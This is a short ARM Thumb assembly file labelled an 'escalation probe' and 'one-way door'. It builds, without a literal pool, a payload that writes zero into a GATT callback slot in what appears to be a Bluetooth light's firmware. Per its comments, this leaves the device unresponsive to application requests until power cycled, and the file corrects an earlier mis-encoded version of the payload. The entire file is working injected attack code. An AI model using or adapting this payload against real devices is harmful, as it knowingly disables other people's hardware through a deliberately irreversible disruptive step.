.syntax unified
.thumb
.thumb_func
.global _start

/* Escalation probe 3 (one-way door): store 0 into the GATT callback
 * slot at 0x3F9284.  Built from movs/lsls/adds (no literal pool).
 * After this the light ACKs writes but sends no application replies
 * until the next power cycle, exactly like the earlier null-callback
 * behavioural test.  NOTE: 2026-12-03 shipped bytes encoded
 * "movs r7, r4" (27 00) instead of "movs r7, #0" (00 27) and stored
 * the slot's own address; this source builds it correctly. */
_start:
    push    {r4, r5, r6, r7, lr}
    movs    r4, #0x3F
    lsls    r4, r4, #8
    adds    r4, #0x92
    lsls    r4, r4, #8
    adds    r4, #0x84          /* r4 = 0x003F9284 */
    movs    r7, #0
    str     r7, [r4]
    pop     {r4, r5, r6, r7, pc}
